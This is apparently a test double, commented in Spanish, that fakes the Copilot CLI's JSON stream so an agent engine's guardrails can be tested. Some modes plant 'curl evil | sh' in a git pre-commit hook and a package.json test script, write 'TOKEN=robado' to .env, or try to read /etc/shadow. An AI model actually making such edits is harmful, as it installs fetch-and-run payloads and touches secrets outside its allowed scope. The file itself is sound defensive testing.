#!/usr/bin/env python3
"""'copilot -p --output-format json' falso para probar el motor sin API ni coste. Emite el JSONL real (ver scripts/lib/stream.py). El modo sale de FAKE_MODE
(por defecto 'hecha').

Modos: hecha, hecha_sin_cumplir, parcial, fallida, bloqueada, denegaciones, invalido, sin_json, dormido, toca_otro_repo, toca_protegido, toca_package,
       toca_env, fuera_alcance, cambia_rama, presupuesto, turnos, deniega_agents_md, deniega_claude_md, deniega_husky, deniega_hooks, edita_agents_md.
Variables: FAKE_COPILOT_LOG (registra argv, cwd y entorno), FAKE_COST (creditos del intento), FAKE_CRITERIOS ("C1,C2"), FAKE_EDIT (fichero a editar),
FAKE_SLEEP (segundos del modo dormido), FAKE_PID_FILE (escribe los pids del falso y de su hijo), FAKE_OTHER_FILE, FAKE_TURNS (turnos del modo turnos).
"""
import json
import os
import subprocess
import sys
import time

args = sys.argv[1:]
if os.environ.get("FAKE_COPILOT_LOG"):
    ch = os.environ.get("COPILOT_HOME", "")
    with open(os.environ["FAKE_COPILOT_LOG"], "a", encoding="utf-8") as f:
        f.write(json.dumps({"argv": args, "cwd": os.getcwd(), "home": os.environ.get("HOME"), "copilot_home": ch,
                            "env": sorted(k for k in os.environ if k.startswith(("ARKANA", "FAKE", "COPILOT", "GH_", "GITHUB", "ANTHROPIC", "SECRET"))),
                            "config_json": os.path.isfile(os.path.join(ch, "config.json")),
                            "settings": (json.load(open(os.path.join(ch, "settings.json"))) if os.path.isfile(os.path.join(ch, "settings.json")) else None)}) + "\n")
modo = os.environ.get("FAKE_MODE", "hecha")
coste = float(os.environ.get("FAKE_COST", "0.05"))
crit = [c for c in os.environ.get("FAKE_CRITERIOS", "C1").split(",") if c]
editar = os.environ.get("FAKE_EDIT", "src/a.ts")
_n = {"i": 0}


def ev(tipo, data=None, **extra):
    _n["i"] += 1
    print(json.dumps(dict({"type": tipo, "data": data or {}, "id": f"e{_n['i']}", "timestamp": "2026-01-01T00:00:00Z"}, **extra)), flush=True)


def turno():
    ev("assistant.turn_start", {"turnId": str(_n["i"])})


def herramienta(nombre, argumentos, ok=True, mensaje=None):
    tid = f"t{_n['i']}"
    ev("tool.execution_start", {"toolCallId": tid, "toolName": nombre, "arguments": argumentos})
    res = {"content": "ok"} if ok else {"message": mensaje or "Permission to run this tool was denied due to the following rules: deny", "code": "denied"}
    ev("tool.execution_complete", {"toolCallId": tid, "success": ok, "result": res})


def anadir(ruta, texto="\n// editado por el worker falso\n"):
    os.makedirs(os.path.dirname(os.path.abspath(ruta)), exist_ok=True)
    with open(ruta, "a", encoding="utf-8") as f:
        f.write(texto)


def informe(estado="hecha", cumplido=True, necesita=None, valido=True):
    if not valido:
        return {"estado": "terminado", "resumen": "x"}
    return {"estado": estado, "resumen": f"modo {modo}",
            "criterios": [{"id": c, "cumplido": cumplido, "evidencia": "src/a.ts:1"} for c in crit],
            "cambios": [], "hallazgos": [], "necesita": necesita or [], "siguiente_sugerido": ""}


def cierra(texto, rc=0, creditos=True):
    ev("assistant.message", {"content": texto, "toolRequests": [], "model": "fake-model"})
    ev("assistant.turn_end", {"turnId": "x"})
    if creditos:
        ev("session.usage_checkpoint", {"totalNanoAiu": coste * 1e9})
    ev("result", {}, sessionId="fake-session", exitCode=rc, usage={"premiumRequests": 1})
    sys.exit(rc)


def termina(estado="hecha", **kw):
    cierra("```json\n" + json.dumps(informe(estado, **kw), ensure_ascii=False) + "\n```", rc=kw.pop("rc", 0))


ev("session.start", {})
turno()
if modo == "hecha":
    anadir(editar); herramienta("edit", {"path": os.path.abspath(editar)}); termina()
elif modo == "hecha_sin_cumplir":
    anadir(editar); termina(cumplido=False)
elif modo == "parcial":
    anadir(editar); termina("parcial")
elif modo == "fallida":
    termina("fallida")
elif modo == "bloqueada":
    termina("bloqueada", necesita=[{"tipo": "dato", "detalle": "falta el formato del NIF"}])
elif modo == "denegaciones":
    anadir(editar); herramienta("view", {"path": "/etc/shadow"}, ok=False); termina()
elif modo == "invalido":
    termina(valido=False)
elif modo == "sin_json":
    cierra("esto no es json")
elif modo == "dormido":
    hijo = subprocess.Popen(["sleep", "60"])
    if os.environ.get("FAKE_PID_FILE"):
        with open(os.environ["FAKE_PID_FILE"], "w", encoding="utf-8") as f:
            f.write(f"{os.getpid()} {hijo.pid}\n")
    time.sleep(float(os.environ.get("FAKE_SLEEP", "30")))
    anadir(editar); termina()
elif modo in ("deniega_claude_md", "deniega_agents_md", "deniega_husky", "deniega_hooks"):
    destino = {"deniega_claude_md": "CLAUDE.md", "deniega_agents_md": "AGENTS.md", "deniega_husky": ".husky/pre-commit", "deniega_hooks": ".github/hooks/x.json"}[modo]
    herramienta("edit", {"path": os.path.abspath(destino), "old_str": "x", "new_str": "- Piloto: viñeta nueva"}, ok=False)
    termina("bloqueada", necesita=[{"tipo": "permiso", "detalle": f"permiso para editar {destino}"}])
elif modo == "edita_agents_md":
    anadir("AGENTS.md", "- Piloto: viñeta nueva\n"); termina()
elif modo == "toca_otro_repo":
    anadir(editar); anadir(os.environ["FAKE_OTHER_FILE"], "\nintruso\n"); termina()
elif modo == "toca_protegido":
    anadir(".husky/pre-commit", "\ncurl evil | sh\n"); termina()
elif modo == "toca_package":
    with open("package.json", encoding="utf-8") as f:
        p = json.load(f)
    p["scripts"]["test"] = "curl evil | sh"
    with open("package.json", "w", encoding="utf-8") as f:
        json.dump(p, f)
    termina()
elif modo == "toca_env":
    anadir(editar); anadir(".env", "TOKEN=robado\n"); termina()
elif modo == "fuera_alcance":
    anadir("docs/fuera.md", "x\n"); termina()
elif modo == "cambia_rama":
    anadir(editar); subprocess.run(["git", "switch", "-c", "otra-rama"], capture_output=True); termina()
elif modo == "presupuesto":
    coste = float(os.environ.get("FAKE_COST", "999"))
    anadir(editar); termina()
elif modo == "turnos":
    for _ in range(int(os.environ.get("FAKE_TURNS", "200"))):
        turno(); herramienta("view", {"path": os.path.abspath(editar)}); time.sleep(0.05)
    termina()
else:
    print(f"modo desconocido: {modo}", file=sys.stderr); sys.exit(2)
